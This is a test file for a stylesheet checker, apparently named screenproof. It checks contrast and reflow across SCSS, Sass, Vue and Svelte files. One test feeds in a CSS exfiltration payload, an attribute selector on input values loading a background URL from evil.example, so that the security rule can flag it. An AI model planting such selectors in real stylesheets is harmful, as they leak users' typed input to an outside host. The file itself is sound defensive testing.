import { afterAll, describe, expect, test } from "bun:test"
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs"
import { tmpdir } from "node:os"
import { dirname, join } from "node:path"
import { defineConfig } from "../src/kernel/define"
import { runRules } from "../src/kernel/runner"
import { compileSass } from "../src/lang/scss/compile"
import { a11yStrictPlugin } from "../src/plugins/a11y-strict"
import { securityStrictPlugin } from "../src/plugins/security-strict"

const repository = join(import.meta.dir, "..")
const contrast = "a11y/contrast"
const reflow = "a11y/reflow"
const folders: string[] = []
afterAll(() => folders.forEach((folder) => rmSync(folder, { recursive: true, force: true })))

const check = async (files: Readonly<Record<string, string>>, rule = contrast, rootDir = repository, options: Readonly<Record<string, unknown>> = {}) =>
  runRules({
    target: "stylesheet fixture",
    project: { rootDir, files: Object.keys(files), readFile: (path) => files[path] },
    config: defineConfig({ rules: { [rule]: ["error", options] } }),
    builtInPlugins: [a11yStrictPlugin, securityStrictPlugin],
  })

/** A project on disk. With `compiler`, its node_modules folder resolves sass-embedded. */
const onDisk = (files: Readonly<Record<string, string>>, compiler = true): string => {
  const root = mkdtempSync(join(tmpdir(), "screenproof-scss-"))
  folders.push(root)
  for (const [path, text] of Object.entries(files)) {
    mkdirSync(dirname(join(root, path)), { recursive: true })
    writeFileSync(join(root, path), text)
  }
  mkdirSync(join(root, "node_modules"), { recursive: true })
  if (compiler) symlinkSync(join(repository, "node_modules/sass-embedded"), join(root, "node_modules/sass-embedded"))
  return root
}

const page = (style: string) => `<!doctype html><html><head><link rel="stylesheet" href="${style}"></head><body><main id="check"></main></body></html>`

describe("SCSS and Sass stylesheets", () => {
  const theme = `
@mixin paint($ink) {
  color: $ink;
  background: white;
}
`
  const main = (ink: string) => `@use "theme";

.card {
  .title & {
    @include theme.paint(${ink});
  }
}
`
  test("checks nested rules and mixins at the authored line", async () => {
    const unsafe = await check({ "src/_theme.scss": theme, "src/main.scss": main("#aaa") })
    expect(unsafe.findings).toEqual([expect.objectContaining({ code: contrast, severity: "error", level: "interval-proved", location: "src/main.scss:4 (.title .card)" })])
    expect(JSON.parse(unsafe.findings[0]!.counterexample!)).toMatchObject({ foreground: "#aaa", background: "white" })
    const safe = await check({ "src/_theme.scss": theme, "src/main.scss": main("#111") })
    expect(safe.findings).toEqual([])
    expect(safe.proved).toEqual([expect.objectContaining({ ruleId: contrast, level: "interval-proved" })])
    expect(safe.trustBoundary).toContainEqual(expect.objectContaining({ surface: "sass-embedded", reason: expect.stringContaining("can use other options") }))
  })

  test("maps a rule of a partial to the partial, through @forward and indented syntax", async () => {
    const files = (ink: string) => ({
      "src/base/_index.scss": '@forward "notice";\n',
      "src/base/_notice.sass": `.notice\n  background: white\n  color: ${ink}\n`,
      "src/app.scss": '// entry\n@use "base";\n',
    })
    const unsafe = await check(files("#aaa"))
    expect(unsafe.findings).toEqual([expect.objectContaining({ severity: "error", location: "src/base/_notice.sass:1 (.notice)" })])
    const safe = await check(files("#111"))
    expect(safe.findings).toEqual([])
    expect(safe.proved).toHaveLength(1)
  })

  test("reports a partial that no entry loads", async () => {
    const result = await check({ "_lonely.scss": ".a { color: #aaa; background: white; }" })
    expect(result.proved).toEqual([])
    expect(result.findings).toEqual([expect.objectContaining({ severity: "inconclusive", location: "_lonely.scss", message: expect.stringContaining("No stylesheet entry") })])
  })

  test("decides reflow of a page that links an SCSS file", async () => {
    const files = (width: string) => ({
      "index.html": page("main.scss"),
      "main.scss": `$wide: ${width};\nhtml { font: 16px/20px monospace; }\nbody { margin: 0;\n  #check { width: $wide; }\n}\n`,
    })
    const unsafe = await check(files("600px"), reflow)
    expect(unsafe.findings.some(({ severity, level }) => severity === "error" && level === "interval-proved")).toBe(true)
    const safe = await check(files("200px"), reflow)
    expect(safe.findings).toEqual([])
    expect(safe.proved.length).toBeGreaterThan(0)
  })

  test("binds an SCSS import to the JSX document that it styles", async () => {
    const files = (width: string) => ({
      "App.tsx": 'import "./main.scss"\nexport const App = () => <main id="check"></main>\n',
      "main.scss": `$wide: ${width};\nhtml { font: 16px/20px monospace; }\nbody { margin: 0;\n  #check { width: $wide; }\n}\n`,
    })
    const unsafe = await check(files("600px"), reflow)
    expect(unsafe.findings).toContainEqual(expect.objectContaining({ severity: "error", level: "interval-proved", location: expect.stringContaining("App.tsx:2") }))
    const safe = await check(files("200px"), reflow)
    expect(safe.findings).toEqual([])
    expect(safe.proved.length).toBeGreaterThan(0)
  })

  test("checks compiled SCSS against the exfiltration policy", async () => {
    const run = (source: string) => check({ "main.scss": source }, "security/css-exfil")
    const unsafe = await run('input { &[value^="a"] { background: url("https://evil.example/a"); } }')
    expect(unsafe.findings).toContainEqual(expect.objectContaining({ severity: "error", location: "main.scss:1" }))
    expect((await run("input { &:focus { color: black; } }")).findings).toEqual([])
    expect((await run("input { color: $ink; }")).findings).toEqual([expect.objectContaining({ severity: "inconclusive", location: "main.scss:1" })])
  })

  test("reads packages and configured load paths", async () => {
    const files = { "main.scss": '@use "kit/colors";\n@use "tokens";\n.a { color: colors.$ink; background: tokens.$paper; }\n' }
    const root = onDisk({ ...files, "node_modules/kit/_colors.scss": "$ink: #aaa;", "design/_tokens.scss": "$paper: white;" })
    const missing = await check(files, contrast, root)
    expect(missing.proved).toEqual([])
    expect(missing.findings).toEqual([expect.objectContaining({ severity: "inconclusive", location: "main.scss:2", message: expect.stringContaining("'tokens'") })])
    const found = await check(files, contrast, root, { sassLoadPaths: ["design"] })
    expect(found.findings).toEqual([expect.objectContaining({ severity: "error", location: "main.scss:3 (.a)" })])
  })

  test("names a compile error, an unknown function and an importer that it does not run", async () => {
    const cases = [
      [".a {\n  color: $ink;\n}", "main.scss:2", "Undefined variable"],
      [".a {\n  color: brand(ink);\n  background: white;\n}", "main.scss:2", "'brand()'"],
      ['@use "pkg:kit";', "main.scss:1", "'pkg:kit'"],
    ] as const
    for (const [source, location, message] of cases) {
      const result = await check({ "main.scss": source })
      expect(result.proved).toEqual([])
      expect(result.findings).toEqual([expect.objectContaining({ severity: "inconclusive", level: "unverified", location, message: expect.stringContaining(message) })])
    }
  })

  test("names a missing compiler", async () => {
    const files = { "main.scss": ".a { color: #aaa; background: white; }" }
    const result = await check(files, contrast, onDisk(files, false))
    expect(result.proved).toEqual([])
    expect(result.findings).toEqual([expect.objectContaining({ severity: "inconclusive", message: expect.stringContaining("'sass-embedded', which is not installed") })])
  })

  test("does not read outside the project, also through a symbolic link", async () => {
    const outside = onDisk({ "_secret.scss": ".secret { color: #aaa; background: white; }" }, false)
    const files = { "main.scss": '@use "linked/secret";' }
    const root = onDisk(files)
    symlinkSync(outside, join(root, "linked"))
    const escape = { "main.scss": `@use "../${outside.split("/").at(-1)}/secret";` }
    for (const project of [files, escape]) {
      const result = await check(project, contrast, root)
      expect(result.proved).toEqual([])
      expect(result.findings).toEqual([
        expect.objectContaining({ severity: "inconclusive", location: "main.scss:1", message: expect.stringContaining("outside the project root") }),
      ])
    }
  })

  test("stops a compilation that does not end", async () => {
    const source = "@function spin($n) { @while true { $n: $n + 1; } @return $n; }\n.a { width: spin(1); }"
    const project = { rootDir: repository, files: new Set(["main.scss"]), readFile: () => source }
    const { sheets } = await compileSass(project, [{ filePath: "main.scss", file: "main.scss", source, syntax: "scss" }], { timeoutMs: 1500 })
    expect(sheets).toEqual([
      expect.objectContaining({ origin: expect.objectContaining({ failure: expect.objectContaining({ message: expect.stringContaining("did not finish in 1500 ms") }) }) }),
    ])
  })

  test("checks style blocks of Vue and Svelte components", async () => {
    for (const file of ["Card.vue", "Card.svelte"]) {
      const component = (ink: string) => {
        const markup = '<p class="a">x</p>'
        return `${file.endsWith("vue") ? `<template>${markup}</template>` : markup}\n\n<style lang="scss" scoped>\n$ink: ${ink};\n.a {\n  color: $ink; background: white;\n}\n</style>\n`
      }
      const unsafe = await check({ [file]: component("#aaa") })
      expect(unsafe.findings).toEqual([expect.objectContaining({ severity: "error", location: `${file}:5 (.a)` })])
      const safe = await check({ [file]: component("#111") })
      expect(safe.findings).toEqual([])
      expect(safe.proved).toHaveLength(1)
    }
  })

  test("keeps the scoped rules of two components apart", async () => {
    const styled = (rules: string) => `<template><p class="a">x</p></template>\n<style scoped>\n${rules}\n</style>\n`
    const result = await check({ "A.vue": styled(".a { color: #111; background: white; }"), "B.vue": styled(".a { color: white; background: #111; }") })
    expect(result.findings).toEqual([])
    expect(result.proved).toHaveLength(1)
  })
})
